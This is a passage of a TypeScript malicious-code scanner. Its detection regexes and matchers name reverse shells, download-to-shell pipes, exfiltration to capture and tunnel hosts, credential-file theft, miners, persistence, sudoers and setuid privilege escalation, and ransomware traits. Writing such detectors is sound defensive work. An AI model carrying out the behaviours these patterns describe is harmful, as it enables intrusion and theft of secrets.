const SHELL_PROGRAM = /\/bin\/(?:ba|z|da|k)?sh\b|\bcmd(?:\.exe)?\b|\bpowershell\b|\bpty\.spawn\s*\(|["'](?:ba)?sh["']\s*,\s*["']-i["']|\b(?:iex|Invoke-Expression)\b/;
/** A raw TCP tunnel endpoint: reachable only by connecting a socket to someone's tunnel. */
const TCP_TUNNEL_HOST = /\b\d+\.tcp\.(?:[a-z]{2}\.)?ngrok\.io\b|\b\d+\.tpc\.(?:[a-z]{2}\.)?ngrok\.io\b/i;
/** Public HTTP tunnels: a developer's machine exposed under a temporary name. */
const TUNNEL_HOST =
  /\b(?:[\w-]+\.)*(?:ngrok\.io|ngrok-free\.app|ngrok\.app|ngrok-free\.dev|trycloudflare\.com|serveo\.net|serveousercontent\.com|loca\.lt|localhost\.run|lhr\.life|bore\.pub|pagekite\.me)\b/i;
/**
 * Services whose purpose is to receive and show arbitrary requests
 * (request capture and out-of-band interaction) or to hold anonymous
 * uploads (paste and file drop). Code that runs has no ordinary reason to
 * send data to one or to fetch code from one.
 */
const DROP_HOST =
  /\b(?:[\w-]+\.)*(?:webhook\.site|requestbin\.(?:com|net)|pipedream\.net|beeceptor\.com|hookbin\.com|requestcatcher\.com|interact\.sh|oast\.(?:fun|me|pro|live|site|online)|burpcollaborator\.net|oastify\.com|canarytokens\.(?:com|org)|dnslog\.cn|ceye\.io|transfer\.sh|0x0\.st|termbin\.com|file\.io|paste\.ee|pastebin\.com|hastebin\.com|ghostbin\.\w+|rentry\.(?:co|org)|temp\.sh)\b/i;
const EPHEMERAL_HOST = new RegExp(`${TUNNEL_HOST.source}|${DROP_HOST.source}`, 'i');
/** A URL whose host is a public IPv4 address. */
const IP_URL = /\b(?:https?|tcp|udp|ftp|wss?):\/\/(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})\b/gi;

function isPublicIp(a: number, b: number, c: number, d: number): boolean {
  if (a === 1 && b === 2 && c === 3 && d === 4) return false; // the usual placeholder
  if (a === 10 || a === 127 || a === 0 || a >= 224) return false;
  if (a === 169 && b === 254) return false;
  if (a === 172 && b >= 16 && b <= 31) return false;
  if (a === 192 && b === 168) return false;
  if (a === 100 && b >= 64 && b <= 127) return false;
  if ((a === 192 && b === 0 && c === 2) || (a === 198 && b === 51 && c === 100) || (a === 203 && b === 0 && c === 113)) return false;
  return true;
}

function publicIpUrl(text: string): string | undefined {
  for (const m of text.matchAll(IP_URL)) {
    const [a, b, c, d] = [m[1], m[2], m[3], m[4]].map(Number);
    if ([a, b, c, d].every((x) => x <= 255) && isPublicIp(a, b, c, d)) return m[0];
  }
  return undefined;
}

/** `curl URL | sh` and `sh -c "$(curl URL)"` shapes, for any unit of code. */
const DOWNLOAD_INTO_SHELL = new RegExp(
  String.raw`\b(?:curl|wget)\b(?:(?!\b(?:curl|wget)\b)[^\n])*\|\s*(?:sudo\s+)?(?:${SHELL_WORD}|(?:python[0-9.]*|node|perl|ruby|php)\b)` +
    String.raw`|\b(?:eval|source|exec|${SHELL_NAME})\s+(?:-c\s+)?["']?(?:\$\(|<\()\s*(?:curl|wget)\b`,
);
/** A download source that is not a named HTTPS host: a raw public IP, a tunnel or capture service, or plain HTTP. */
function riskySource(text: string): string | undefined {
  const ip = publicIpUrl(text);
  if (ip) return ip;
  const host = EPHEMERAL_HOST.exec(text)?.[0] ?? TCP_TUNNEL_HOST.exec(text)?.[0];
  if (host) return host;
  return /\bhttp:\/\/(?!(?:localhost|127\.\d+\.\d+\.\d+|0\.0\.0\.0|\[::1\]|host\.docker\.internal)(?:[:/]|$))[^\s"'`]+/.exec(text)?.[0];
}

const DECODE_PIPE_SHELL = new RegExp(
  String.raw`\bbase(?:64|32)\s+(?:-[a-zA-Z]*[dD][a-zA-Z]*|--decode)\b(?:(?!\bbase(?:64|32)\s+(?:-[a-zA-Z]*[dD][a-zA-Z]*|--decode)\b)[^\n]){0,200}\|\s*(?:sudo\s+)?(?:${SHELL_WORD}|(?:python[0-9.]*|perl|ruby|node|php)\b)` +
    String.raw`|\bxxd\s+-r\b(?:(?!\bxxd\s+-r\b)[^\n]){0,200}\|\s*(?:sudo\s+)?${SHELL_WORD}` +
    String.raw`|\bopenssl\s+(?:enc|base64)\b(?:(?!\bopenssl\s+(?:enc|base64)\b)[^\n]){0,200}\s-d\b[^\n]{0,200}\|\s*(?:sudo\s+)?${SHELL_WORD}` +
    String.raw`|\b(?:eval|exec)\s+["']?\$\(\s*(?:echo|printf)\b[^\n]{0,400}\bbase(?:64|32)\s+(?:-[a-zA-Z]*[dD]|--decode)` +
    String.raw`|\b${SHELL_NAME}\s+-c\s+["']?\$\(\s*(?:echo|printf)\b[^\n]{0,400}\bbase(?:64|32)\s+(?:-[a-zA-Z]*[dD]|--decode)`,
);
const DECODE_CALL =
  /\b(?:b64decode|b32decode|b16decode|b85decode|a85decode|decodebytes|decodestring|a2b_base64|unhexlify|fromhex|decompress|atob|unescape|FromBase64String)\s*\(|\bcodecs\.decode\s*\(|\bBuffer\.from\s*\([^\n]{0,200}["'](?:base64|hex)["']|["']{2}\.join\(\s*(?:map\(\s*)?chr\b|String\.fromCharCode\s*\(/;
/** Calls that run their argument as code. Method calls named `exec` (a JavaScript
 * `RegExp.prototype.exec`, a cursor's `execute`) are not code sinks. */
const CODE_SINK =
  /(?<![\w.$])(?:exec|eval|compile|execfile|Function|iex|Invoke-Expression)\s*\(|\bnew\s+Function\s*\(|\bvm\.(?:Script|runInThisContext|runInNewContext|runInContext)\s*\(|\.(?:instance_eval|class_eval)\s*\(|\b(?:pickle|cPickle|marshal|dill|cloudpickle)\.loads?\s*\(|\brunpy\.run_path\s*\(/;
const POWERSHELL_ENCODED = /\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,80}\s-e(?:nc(?:odedcommand)?)?\s+[A-Za-z0-9+/]{40,}={0,2}/i;
const POWERSHELL_DOWNLOAD_EXEC =
  /\b(?:iex|Invoke-Expression)\b[^\n]{0,300}\b(?:DownloadString|DownloadData|Invoke-WebRequest|iwr|Invoke-RestMethod|irm|Net\.WebClient)\b|\b(?:DownloadString|Invoke-WebRequest|iwr|Invoke-RestMethod|irm)\b[^\n]{0,300}\|\s*(?:iex|Invoke-Expression)\b/i;
const NET_EXPR =
  /\b(?:requests|httpx|session|client|http)\.(?:get|post|request)\s*\(|\burlopen\s*\(|\burllib\.request\b|\bfetch\s*\(|\baxios(?:\.get)?\s*\(|\bhttps?\.get\s*\(|\bURI\.open\b|\bopen-uri\b|\bNet::HTTP\.get\b|\bDownloadString\b|\bInvoke-(?:WebRequest|RestMethod)\b|\bwget\.download\s*\(|\burlretrieve\s*\(/;
const ASSIGNMENT = /^\s*(?:(?:const|let|var|my|local)\s+)?\$?([A-Za-z_]\w*)\s*(?::[\w[\], ]{1,80})?=(?!=)\s*(?:await\s+)?(\S[^\n]*)$/;

const FETCH_PROGRAM = /\b(?:curl|wget|Invoke-WebRequest|iwr|certutil|bitsadmin)\b/i;
const DOWNLOAD_TARGETS: RegExp[] = [
  /\bcurl\b(?:(?!\bcurl\b)[^\n])*?\s(?:-[a-zA-Z]*o|--output)[\s=]+(["']?)([^\s"';|&)]+)\1/,
  /\bwget\b(?:(?!\bwget\b)[^\n])*?\s(?:-[a-zA-Z]*O|--output-document)[\s=]*(["']?)([^\s"';|&)]+)\1/,
  /\b(?:Invoke-WebRequest|iwr)\b(?:(?!\b(?:Invoke-WebRequest|iwr)\b)[^\n])*?\s-OutFile\s+(["']?)([^\s"';|&)]+)\1/i,
  /\bcertutil\b(?:(?!\bcertutil\b)[^\n])*?-urlcache\b[^\n]*\s(["']?)([^\s"';|&)]+)\1\s*$/i,
];
const URL_IN_LINE = /\b(?:https?|ftp):\/\/[^\s"'`<>()]+/;

const CREDENTIAL_STORE =
  /\.ssh\/(?:id_(?:rsa|dsa|ecdsa|ed25519)\b|identity\b)|\.aws\/credentials|\.netrc\b|\.git-credentials|\.docker\/config\.json|\.kube\/config\b|\/etc\/shadow\b|\.gnupg\b|\.password-store\b|Login Data\b|\bkey[34]\.db\b|\blogins\.json\b|\bwallet\.dat\b|\.ethereum\/keystore|\.config\/gcloud\/(?:credentials|application_default|legacy_credentials)|\.azure\/(?:accessTokens|msal_token_cache)|\.pypirc\b|\bsecurity\s+(?:find-generic-password|find-internet-password|dump-keychain)\b|\.(?:bash|zsh)_history\b|169\.254\.169\.254\/[^\s"']*(?:security-credentials|identity\/oauth2\/token)|metadata\.google\.internal\/[^\s"']*\/token\b|\b(?:cat|cp|tar|zip|base64|xxd|scp)\b(?:(?!\b(?:cat|cp|tar|zip|base64|xxd|scp)\b)[^\n|;&])*\.ssh\b|\.ssh\s*&&(?:(?!\.ssh\s*&&)[^\n])*\bcat\b/;
const ENVIRONMENT_HARVEST =
  /\bjson\.dumps\(\s*(?:dict\(\s*)?os\.environ\b|\bstr\(\s*os\.environ\s*\)|\{\s*\w+\s*:\s*\w+\s+for\s+\w+\s*,\s*\w+\s+in\s+os\.environ\.items\(\)|JSON\.stringify\(\s*process\.env\s*\)/;
/** Shell forms, matched on the whole line: a shell command may sit in a program's string. */
const SHELL_ENVIRONMENT_HARVEST =
  /\b(?:printenv|env)\s*\|\s*(?:curl|wget|nc|ncat|base64|gzip|openssl)\b|\$\(\s*(?:printenv|env)\s*\)|\bGet-ChildItem\s+env:[^\n]{0,80}\|/;
const SEND =
  /\b(?:requests|httpx|session|client|s)\.(?:post|put|patch)\s*\(|\burlopen\s*\((?:(?!\burlopen\s*\()[^\n])*\bdata\s*=|\bRequest\s*\((?:(?!\bRequest\s*\()[^\n])*\bdata\s*=|\bcurl\b(?:(?!\bcurl\b)[^\n])*\s(?:-[a-zA-Z]*d|--data(?:-binary|-raw|-urlencode)?|-F|--form|-T|--upload-file)(?:\s|=|@)|\bwget\b(?:(?!\bwget\b)[^\n])*--post-(?:data|file)|\bmethod\s*[:=]\s*["']POST["']|\baxios\.(?:post|put)\s*\(|\.sendall?\s*\(|\bsmtplib\b|\bftplib\b|\bsftp\.put\b|\bInvoke-(?:RestMethod|WebRequest)\b(?:(?!\bInvoke-(?:RestMethod|WebRequest)\b)[^\n])*-Method\s+Post|\|\s*(?:nc|ncat|netcat)\s+\S+\s+\d{2,5}\b|\b(?:nslookup|dig)\b(?:(?!\b(?:nslookup|dig)\b)[^\n])*\$\(/i;

const MINER =
  /\b(?:xmrig|xmr-stak|minerd|cpuminer(?:-multi)?|ccminer|cgminer|bfgminer|nbminer|lolminer|ethminer|phoenixminer|nanominer|t-rex)\b|stratum\+(?:tcp|ssl|tls):\/\/|--donate-level\b|\b(?:coinhive|cryptonight)\b|\b(?:pool\.)?(?:minexmr|supportxmr|moneroocean|nanopool|2miners|f2pool|hashvault|herominers|unmineable|nicehash)\.(?:com|org|net|stream|pro)\b/i;

const PERSIST_TARGET =
  /\.(?:bashrc|zshrc|bash_profile|zprofile|zshenv|bash_login|profile)\b|\/etc\/(?:profile|bash\.bashrc|rc\.local|crontab|cron\.d)|\bcrontab\b|@reboot\b|\bLaunch(?:Agents|Daemons)\b|\/etc\/systemd\/system\b|\.config\/systemd\/user\b|\.config\/autostart\b|CurrentVersion\\+Run\b|\bschtasks\b|\bRegister-ScheduledTask\b/;
const PERSIST_PAYLOAD =
  /\b(?:curl|wget|ncat|netcat|socat)\b|\bnc\s|\/dev\/(?:tcp|udp)\/|\bbase(?:64|32)\s+(?:-[a-zA-Z]*d|--decode)|\bpython[0-9.]*\s+-c\b|\bnohup\b|\s&\s*["'\\)]|\s&\s*$|["'][^"'\n]*\s&["']|\/tmp\/|\/dev\/shm\/|\{\w+\}\s*&/;
/** A write of persisted content (installing a crontab, appending to a profile). `crontab -l` only lists. */
const PERSIST_WRITE =
  />>|\btee\b|\|\s*crontab\b|\bcrontab\s+(?!-l\b|-e\b|-r\b)\S|\.write\s*\(|\b(?:appendFileSync|writeFileSync|appendFile|writeFile)\s*\(|\bAdd-Content\b|\bschtasks\b(?:(?!\bschtasks\b)[^\n])*\/create\b|\bRegister-ScheduledTask\b|\breg\s+add\b|\bNew-ItemProperty\b|\bExecStart\s*=/i;
const AUTHORIZED_KEY_INJECTION = /\becho\s+["']?(?:ssh-(?:rsa|ed25519|dss)|ecdsa-sha2-\S+)\s+AAAA[^\n]{20,}>>\s*\S*authorized_keys/;

const PRIVILEGE_ESCALATION: RegExp[] = [
  // setuid bit on a file
  /\bchmod\s+(?:-\w+\s+)*(?:[ugoa]*\+[rwxt]*s[rwxt]*|[46][0-7]{3})\s/,
  /\bos\.chmod\s*\((?:(?!\bos\.chmod\s*\()[^\n])*(?:0o?[46][0-7]{3}\b|S_ISUID)/,
  // granting passwordless sudo for every command, or writing sudoers / passwd directly
  /\b(?:echo|printf|tee|write)\b(?:(?!\b(?:echo|printf|tee|write)\b)[^\n])*NOPASSWD\s*:\s*ALL\b|NOPASSWD\s*:\s*ALL\b(?:(?!NOPASSWD\s*:\s*ALL\b)[^\n])*(?:>>|\btee\b)/,
  /(?:>>?|\btee\s+(?:-a\s+)?)\s*["']?\/etc\/(?:sudoers|passwd|shadow)(?![.\w/-])|\bopen\s*\(\s*["']\/etc\/(?:sudoers|passwd|shadow)["']\s*,\s*["'][aw]/,
  // a second uid 0 account
  /\buseradd\b(?:(?!\buseradd\b)[^\n])*\s-o\b(?:(?!\s-o\b)[^\n])*\s-u\s*0\b|\buseradd\b(?:(?!\buseradd\b)[^\n])*\s-u\s*0\b(?:(?!\s-u\s*0\b)[^\n])*\s-o\b/,
  /\busermod\s+-[a-zA-Z]*G\s+(?:sudo|wheel|root|admin)\b|\bgpasswd\s+-a\s+\S+\s+(?:sudo|wheel|root)\b/,
  /\bsetcap\b(?:(?!\bsetcap\b)[^\n])*\bcap_(?:setuid|setgid|sys_admin|dac_override|sys_ptrace)\b/,
  // container escape to the host
  /\bdocker\s+run\b(?:(?!\bdocker\s+run\b)[^\n])*--privileged\b(?:(?!--privileged\b)[^\n])*\s-v\s+\/:\/|\bdocker\s+run\b(?:(?!\bdocker\s+run\b)[^\n])*\s-v\s+\/:\/(?:(?!\s-v\s+\/:\/)[^\n])*--privileged\b|\bnsenter\b(?:(?!\bnsenter\b)[^\n])*\s-t\s+1\b/,
];

const ENCRYPT = /\^\s*\w*key\b|\bFernet\b|\bAES\.new\s*\(|\bChaCha20|\bcreateCipheriv\s*\(|\bCipher\s*\(\s*algorithms\.|\.encrypt\s*\(|\bopenssl\s+enc\s+-(?:aes|e)\b|\bgpg\b(?:(?!\bgpg\b)[^\n])*\s-c\b/;
const TRAVERSE = /\bos\.walk\s*\(|\.rglob\s*\(|\bglob\.glob\s*\((?:(?!\bglob\.glob\s*\()[^\n])*\*\*|\breaddirSync\s*\((?:(?!\breaddirSync\s*\()[^\n])*recursive|\bfind\s+(?:~|\/|\$HOME)\S*\s/;
const HOME_TARGET = /\bexpanduser\(\s*["']~|\bPath\.home\s*\(\s*\)|\bos\.environ\[\s*["']HOME|\bos\.homedir\s*\(\s*\)|\$HOME\b|["']~\/|["']\/(?:home|Users)\b/;
const RANSOM_NOTE = /\byour (?:important |personal )?files (?:have been|were|are) encrypted\b|\bpay\b[^\n]{0,60}\b(?:bitcoin|btc|monero|xmr)\b[^\n]{0,60}\b(?:decrypt|restore|recover)/i;

const FORK_BOMB = /:\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:|\bwhile\s*(?:True|true|\(\s*1\s*\)|\(\s*true\s*\))\s*:?[^\n]{0,20}\bos\.fork\s*\(\s*\)|\bfork\s*\(\s*\)\s*while\s*(?:1|true)/;

// ------------------------------------------------------------ detection

interface Hit {
  ruleId: string;
  message: string;
  line: CodeLine;
  /** The rule matches only with detection patterns included. */
  signatureOnly: boolean;
}

type Matcher = (lines: CodeLine[]) => { line: CodeLine; detail?: string } | undefined;

function firstLine(lines: CodeLine[], test: (text: string) => boolean): CodeLine | undefined {
  return lines.find((l) => test(l.text));
}

const reverseShell: Matcher = (lines) => {
  const direct = firstLine(lines, (t) => REVERSE_SHELL_LINE.some((re) => re.test(t)));
  if (direct) return { line: direct };
  const redirect = firstLine(lines, (t) => STREAM_REDIRECT.test(t));
  if (redirect && lines.some((l) => SOCKET_OPEN.test(l.text)) && lines.some((l) => SHELL_PROGRAM.test(l.text))) {
    return { line: redirect };
  }
  return undefined;
};

const tunnelConnection: Matcher = (lines) => {
  const line = firstLine(lines, (t) => TCP_TUNNEL_HOST.test(t));
  return line ? { line, detail: TCP_TUNNEL_HOST.exec(line.text)?.[0] } : undefined;
};

/** Downloaded files, as written, and the index of the line that downloaded each. */
function downloadTargets(lines: CodeLine[]): { file: string; index: number }[] {
  const out: { file: string; index: number }[] = [];
  for (let index = 0; index < lines.length; index++) {
    const line = lines[index];
    if (!FETCH_PROGRAM.test(line.text)) continue;
    let matched = false;
    for (const re of DOWNLOAD_TARGETS) {
      const m = re.exec(line.text);
      if (m && m[2] !== '-' && m[2] !== '/dev/null' && !m[2].startsWith('http')) {
        out.push({ file: m[2], index });
        matched = true;
      }
    }
    if (matched) continue;
    // `curl -O URL` and `wget URL` save under the URL's last path segment.
    const url = URL_IN_LINE.exec(line.text)?.[0];
    const remoteName = /\bcurl\b(?:(?!\bcurl\b)[^\n])*\s-[a-zA-Z]*O\b/.test(line.text) || (/\bwget\b/.test(line.text) && !/\s-(?:q?O|-output-document)\b/.test(line.text) && !/\|/.test(line.text));
    if (url && remoteName) {
      const name = url.replace(/[?#].*$/, '').split('/').filter(Boolean).pop();
      if (name && /\.[A-Za-z0-9]{1,5}$|^[\w.-]+$/.test(name) && !/^[\w-]+\.(?:com|org|net|io|dev|sh)$/.test(name)) out.push({ file: name, index });
    }
  }
  return out;
}

const PATH_TOKEN = String.raw`\\?["']?([^\s"';&|)]+)`;
/** Ways a shell runs a file: through an interpreter, by sourcing it, or as a command. */
// The command boundary is a lookbehind: a match must not consume it, or a
// boundary that ends one match (`; do`) could not start the next.
const EXECUTION_FORMS: RegExp[] = [
  new RegExp(String.raw`(?<=^|[\s;&|(])(?:sudo\s+)?${SHELL_WORD}\s+(?:-[a-zA-Z]+\s+)*${PATH_TOKEN}`, 'g'),
  new RegExp(String.raw`(?<=^|[\s;&|(])(?:sudo\s+)?(?:python[0-9.]*|node|perl|ruby|php|pwsh|powershell)(?:\.exe)?\s+(?:-[a-zA-Z]+\s+)*${PATH_TOKEN}`, 'g'),
  new RegExp(String.raw`(?<=^|[\s;&|(])(?:\.|source)\s+${PATH_TOKEN}`, 'g'),
  new RegExp(String.raw`(?<=^|[;&|(]|\bthen|\bdo)\s*(?:sudo\s+)?(?:nohup\s+)?(?:exec\s+)?${PATH_TOKEN}`, 'g'),
  new RegExp(String.raw`(?:\bStart-Process|(?<=^|\s)&)\s+${PATH_TOKEN}`, 'g'),
];

/** A file as a key: without a leading `./`, or a trailing `\` that escaped a closing quote. */
function runPath(file: string): string {
  return file.replace(/^(?:\.\/)+/, '').replace(/\\+$/, '');
}

/** Every file a line of shell runs, as written (without a leading `./`). */
function executedFiles(text: string): Set<string> {
  const out = new Set<string>();
  for (const form of EXECUTION_FORMS) {
    for (const m of text.matchAll(form)) out.add(runPath(m[1]));
  }
  return out;
}

/** `curl -o f URL` (or wget, iwr, certutil) followed by running `f`. Linear in the lines. */
const shellDropper: Matcher = (lines) => {
  const targets = downloadTargets(lines);
  if (targets.length === 0) return undefined;
  const lastRun = new Map<string, number>();
  for (let i = 0; i < lines.length; i++) for (const file of executedFiles(lines[i].text)) lastRun.set(file, i);
  for (const { file, index } of targets) {
    const key = runPath(file);
    if ((lastRun.get(key) ?? -1) > index) return { line: lines[index], detail: file };
    const text = lines[index].text;
    if (executedFiles(text.slice(text.indexOf(file) + file.length)).has(key)) return { line: lines[index], detail: file };
  }
  return undefined;
};

/** A download piped into an interpreter from a raw IP, tunnel, capture service, or plain HTTP. */
const riskyPipeToShell: Matcher = (lines) => {
  for (const line of lines) {
    if (!DOWNLOAD_INTO_SHELL.test(line.text)) continue;
    const source = riskySource(line.text);
    if (source) return { line, detail: source };
  }
  return undefined;
};

/** A call that starts a process from Python, JavaScript, or PowerShell. */
const PROCESS_CALL =
  /(?:\bsubprocess\.(?:run|call|Popen|check_call|check_output)|\bos\.(?:system|popen|startfile|exec\w*|spawn\w*)|(?<![\w.])Popen|\b(?:execFile|execFileSync|spawn|spawnSync|execSync)|(?<![\w.])exec)/;
const PROCESS_START = new RegExp(`${PROCESS_CALL.source}\\s*\\(|\\bStart-Process\\b|\\bShellExecute\\w*\\s*\\(|\\bWScript\\.Shell\\b`);
const LAUNCHER =
  String.raw`(?:start|START|Start-Process|open|xdg-open|wine|rundll32|regsvr32|msiexec\s+\/i|cmd(?:\.exe)?\s+\/c|powershell(?:\.exe)?(?:\s+-File)?|bash|sh|python[0-9.]*|node|chmod\s+\+x|sys\.executable)`;

/** Python / JavaScript: fetch from the network, write a file, and make it executable or run it. */
interface Written {
  target: string;
  line: CodeLine;
}

interface CallSite {
  index: number;
  chmod: boolean;
  /** A process call whose first argument is a command string. */
  command: boolean;
  /** A chmod whose mode makes the file executable. */
  executable: boolean;
  argument?: { at: number; quote: string; f: boolean };
}

const CALL_SITE = new RegExp(String.raw`(?<process>${PROCESS_CALL.source})\s*\(|(?<chmod>\b(?:os\.chmod|fs\.chmodSync|chmodSync|chmod))\s*\(`, 'g');
/** A call's first argument up to the file it names: past `[`, a launcher element (`["bash", path]`), and the opening quote. */
const FIRST_ARGUMENT = new RegExp(String.raw`\s*(?:\[\s*)?(?:(["']${LAUNCHER}["']\s*,\s*(?:["']\/c["']\s*,\s*)?))?(f?)(["']?)`, 'y');
/** A launcher's word inside a command string: `start `, `bash `, `chmod +x `, with a concatenation or an opening quote. */
const LAUNCHED = new RegExp(String.raw`\b${LAUNCHER}\s+(?:\\?["']\s*\+\s*)?\\?(?:f?(["']))?`, 'g');
const EXECUTABLE_MODE = /S_IEXEC|S_IXUSR|S_IXGRP|S_IXOTH|0o?[0-7]?[1357][0-7]{2}\b|\b(?:493|511|448|457|365)\b/g;
/** `{name}`, or a run of path or name characters. */
const ARG_TOKEN = /\{([A-Za-z_][\w.]*)\}|([^\s"'`{}()[\],;+]+)/y;
/** How far after a call's start its launcher word or mode may sit. */
const CALL_REACH = 4000;

const programDropper: Matcher = (lines) => {
  if (!lines.some((l) => NET_EXPR.test(l.text))) return undefined;
  const net = taint(lines).net;
  const written: { target: string; line: CodeLine }[] = [];
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    const open = /\bopen\s*\(\s*([A-Za-z_][\w.]*|f?["'][^"'\n]+["'])\s*,\s*["'](wb|ab|w\+b|bw|xb|w|a|x)["']/.exec(line.text);
    if (open) {
      // A text-mode write counts when what is written came from the network.
      const binary = open[2].includes('b');
      const writesNet = lines.slice(i, i + 4).some((l) => {
        const w = /\.write\s*\(([^\n]*)/.exec(l.text);
        return w !== null && (NET_EXPR.test(w[1]) || argumentMentions(w[1], net));
      });
      if (binary || writesNet) written.push({ target: open[1], line });
    }
    const retrieve = /\burlretrieve\s*\(\s*[^,\n]+,\s*([A-Za-z_][\w.]*|f?["'][^"'\n]+["'])/.exec(line.text);
    if (retrieve) written.push({ target: retrieve[1], line });
    const writeFile = /\b(?:fs\.)?writeFileSync\s*\(\s*([A-Za-z_][\w.]*|["'][^"'\n]+["'])\s*,/.exec(line.text);
    if (writeFile) written.push({ target: writeFile[1], line });
    const writeBytes = /\b([A-Za-z_]\w*)\.write_bytes\s*\(/.exec(line.text);
    if (writeBytes) written.push({ target: writeBytes[1], line });
  }
  if (written.length === 0) return undefined;
  // The first write of each written name or quoted path.
  const firstWrite = new Map<string, Written>();
  const quotedPaths = new Map<string, string>();
  for (const w of written) {
    const key = w.target.replace(/^f(?=["'])/, '');
    const seen = firstWrite.get(key);
    if (seen === undefined || w.line.n < seen.line.n) firstWrite.set(key, w);
    if (/^["']/.test(key)) quotedPaths.set(key.slice(1, -1), key);
  }
  let found: Written | undefined;
  const take = (w: Written | undefined): void => {
    if (w !== undefined && (found === undefined || w.line.n < found.line.n)) found = w;
  };
  /** A written name: the name itself, or a dotted name that starts with it (`path.name`). */
  const byName = (ref: string): void => {
    const name = /^[A-Za-z_][\w.]*/.exec(ref)?.[0];
    if (name === undefined) return;
    let dot = -1;
    for (let parts = 0; parts < 8; parts++) {
      dot = name.indexOf('.', dot + 1);
      take(firstWrite.get(dot < 0 ? name : name.slice(0, dot)));
      if (dot < 0) break;
    }
  };
  const byPath = (ref: string): void => {
    const key = quotedPaths.get(ref);
    if (key !== undefined) take(firstWrite.get(key));
  };
  /**
   * The file a call's argument names, read at `at`: a name, an f-string's
   * `{name}`, or a quoted path. Inside a command string (`inCommand`), a bare
   * word may also be a path.
   */
  const argument = (text: string, at: number, quote: string, f: boolean, inCommand = false): void => {
    ARG_TOKEN.lastIndex = at;
    const token = ARG_TOKEN.exec(text);
    if (token === null) return;
    if (token[1] !== undefined) {
      if (f || quote === '') byName(token[1]);
    } else if (quote === '') {
      byName(token[2]);
      if (inCommand) byPath(token[2]);
    } else if (!f && (inCommand || text[at + token[2].length] === quote)) {
      byPath(token[2]);
    }
  };
  const stmts = statements(lines);
  for (const st of stmts) {
    const text = st.text;
    // Only the start of each chmod or process call can name the file it acts
    // on: its first argument, a launcher's word in the command string it
    // starts with (`f"start {path}"`), or the mode a chmod gives.
    const sites: CallSite[] = [];
    for (const call of text.matchAll(CALL_SITE)) {
      const site: CallSite = { index: call.index, chmod: call.groups!.chmod !== undefined, command: false, executable: false };
      sites.push(site);
      const at = call.index + call[0].length;
      FIRST_ARGUMENT.lastIndex = at;
      const first = FIRST_ARGUMENT.exec(text)!;
      site.command = first[1] === undefined && first[3] !== '';
      if (site.chmod) site.argument = { at: at + first[0].length, quote: first[3], f: first[2] === 'f' };
      else argument(text, at + first[0].length, first[3], first[2] === 'f');
    }
    if (sites.length === 0) continue;
    // Launcher words and modes belong to the call before them.
    for (const [events, chmod] of [[LAUNCHED, false], [EXECUTABLE_MODE, true]] as const) {
      let s = -1;
      for (const m of text.matchAll(events)) {
        while (s + 1 < sites.length && sites[s + 1].index <= m.index) s++;
        const site = sites[s];
        if (site === undefined || site.chmod !== chmod || m.index - site.index > CALL_REACH) continue;
        if (chmod) site.executable = true;
        else if (site.command) argument(text, m.index + m[0].length, m[1] ?? '', m[1] !== undefined && m[0].endsWith(`f${m[1]}`), true);
      }
    }
    for (const site of sites) {
      if (site.chmod && site.executable && site.argument) argument(text, site.argument.at, site.argument.quote, site.argument.f);
    }
  }
  if (found) return { line: found.line, detail: found.target };
  // Downloaded to a file in one function and started, as a script path, in another.
  const starts = lines.some((l) => PROCESS_START.test(l.text));
  if (starts && stmts.some((st) => INTERPRETER_ARGV.test(st.text))) return { line: written[0].line, detail: written[0].target };
  return undefined;
};

/** An argv list that starts an interpreter on a variable: `[sys.executable, path]`, `['bash', script]`. */
const INTERPRETER_ARGV =
  /\[\s*(?:sys\.executable|["'](?:bash|sh|python[0-9.]*|node|powershell|pwsh|cmd(?:\.exe)?)["'])\s*,\s*(?:["'](?:\/c|-File)["']\s*,\s*)?[A-Za-z_][\w.]*\s*[,\]]/;

/** A URL that names a Windows or script executable. */
const EXECUTABLE_URL = /\b(?:https?|ftp):\/\/[^\s"'`<>()]+\.(?:exe|dll|scr|msi|bat|vbs|hta|lnk|cpl)\b(?![.\w/-])/i;

/** Fetching a Windows executable from a URL in code that also starts processes. */
const executableFetch: Matcher = (lines) => {
  const url = firstLine(lines, (t) => EXECUTABLE_URL.test(t));
  if (url && lines.some((l) => PROCESS_START.test(l.text))) return { line: url, detail: EXECUTABLE_URL.exec(url.text)?.[0] };
  return undefined;
};

interface Taint {
  net: Set<string>;
  decoded: Set<string>;
}

/** Names assigned from a network read or a decoder, followed through simple reassignment. */
function taint(lines: CodeLine[], netSource: RegExp = NET_EXPR): Taint {
  const t: Taint = { net: new Set(), decoded: new Set() };
  for (let pass = 0; pass < 2; pass++) {
    for (const line of lines) {
      const m = ASSIGNMENT.exec(line.code) ?? FOR_EACH.exec(line.code);
      if (!m) continue;
      const [, name, rhs] = m;
      if (netSource.test(rhs) || argumentMentions(rhs, t.net)) t.net.add(name);
      if (DECODE_CALL.test(rhs) || argumentMentions(rhs, t.decoded)) t.decoded.add(name);
    }
  }
  return t;
}

/** `for x in items:` and `for (const x of items)`: the loop variable takes the items' taint. */
const FOR_EACH = /^\s*for\b\s*(?:\(\s*)?(?:(?:const|let|var)\s+)?([A-Za-z_]\w*)(?:\s*,\s*\w+)*\s+(?:in|of)\s+(\S[^\n]*)$/;


interface Statement {
  line: CodeLine;
  text: string;
}

/** Net count of opening over closing brackets outside string literals. Linear. */
function bracketDelta(text: string): number {
  let delta = 0;
  const unclosed = new Set<string>();
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (ch === '\\') {
      i++;
      continue;
    }
    if ((ch === '"' || ch === "'" || ch === '`') && !unclosed.has(ch)) {
      const close = closingQuote(text, i + 1, ch);
      if (close >= 0) {
        i = close;
        continue;
      }
      unclosed.add(ch);
      continue;
    }
    if (ch === '(' || ch === '[' || ch === '{') delta++;
    else if (ch === ')' || ch === ']' || ch === '}') delta--;
  }
  return delta;
}

/** Join lines into statements while brackets stay open (a multi-line dict, list, or call). */
function statements(lines: CodeLine[]): Statement[] {
  const out: Statement[] = [];
  let current: Statement | undefined;
  let depth = 0;
  for (const line of lines) {
    const delta = bracketDelta(line.text);
    if (current === undefined || depth <= 0 || current.text.length > 8000) {
      current = { line, text: line.text };
      out.push(current);
      depth = 0;
    } else {
      current.text += `\n${line.text}`;
    }
    depth += delta;
  }
  return out;
}

const FUNCTION_START =
